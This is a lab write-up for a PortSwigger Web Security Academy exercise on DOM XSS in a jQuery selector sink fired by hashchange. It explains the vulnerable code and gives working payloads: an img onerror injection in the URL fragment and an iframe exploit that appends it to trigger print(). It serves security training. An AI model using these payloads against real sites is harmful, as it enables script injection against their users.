---
title: "DOM XSS with jQuery and hashchange | PortSwigger"
description: >-
  DOM XSS with jQuery and hashchange notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# DOM XSS with jQuery and hashchange

### DOM XSS in JQuery Selector Sink Using a Hashchange Event

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event" %}

This lab contains a client-side XSS vulnerability on the homepage. The code uses the `$()` selector function of jQuery to automatically target an article whose title has passed via `location.hash`. The goal of the lab is to obtain an exploit that, when a visitor opens it, calls `print()` in his browser.

{% code overflow="wrap" %}
```javascript
$(window).on('hashchange', function(){
   var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
   if (post) post.get(0).scrollIntoView();
});
```
{% endcode %}

* The function recovers the URL fragment (`window.location.hash`), removes the `#` with `slice(1)` and decodes it with `decodeURIComponent`.
* This text is then concatenated directly in a jQuery `:contains(...)` selector. Since there is no exhaust, specially constructed content can break the syntax and inject HTML/JS via vectors such as `onerror` attributes.
* The code only triggers the action when the hash changes (`hashchange`), so a simple initial link without hash will not trigger anything until the fragment is changed on the customer side.

<figure><img src="../../.gitbook/assets/{75B58B79-B8E8-4E61-9F0F-2BA78CC97674}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{9FABD413-D13E-4D1F-AE12-C52F44582129}.png" alt=""><figcaption></figcaption></figure>

* We take advantage of the fact that the modification of `#` triggers the event. The exploit must therefore force the victim's browser to load a URL with a fragment containing the payload.
* A common method is to use a `<iframe>` referring to the target page, then, during `onload`, dynamically modify its `src` to add the malicious fragment (which will cause `hashchange` and the execution of the vulnerable selector).
* The injected payload must cause `print()` to be executed in the context of the victim.

Basic injection to cause an image error (test):

```javascript
#<img src="test" onerror=alert(0)>
```

<figure><img src="../../.gitbook/assets/{D8906418-2217-4140-BAA6-88590C5C9646}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{DF13872F-5551-449B-BD26-9FC153B38BE5}.png" alt=""><figcaption></figcaption></figure>

* Exploit via iframe — first version (alert):

{% code overflow="wrap" %}
```javascript
<iframe src="https://0ae1001d04e8f3e6821eeced00310035.web-security-academy.net/#" onload="this.src += '<img src=0 onerror=alert(0)>'"></iframe>
```
{% endcode %}

* Final Exploit for `print()` (adapted version):

{% code overflow="wrap" %}
```javascript
<iframe src="https://0ae1001d04e8f3e6821eeced00310035.web-security-academy.net/#" onload="this.src += '<img src=0 onerror=print()>'"></iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{1098B7F6-49F7-4AB7-9300-F0E5029C0F16}.png" alt=""><figcaption></figcaption></figure>
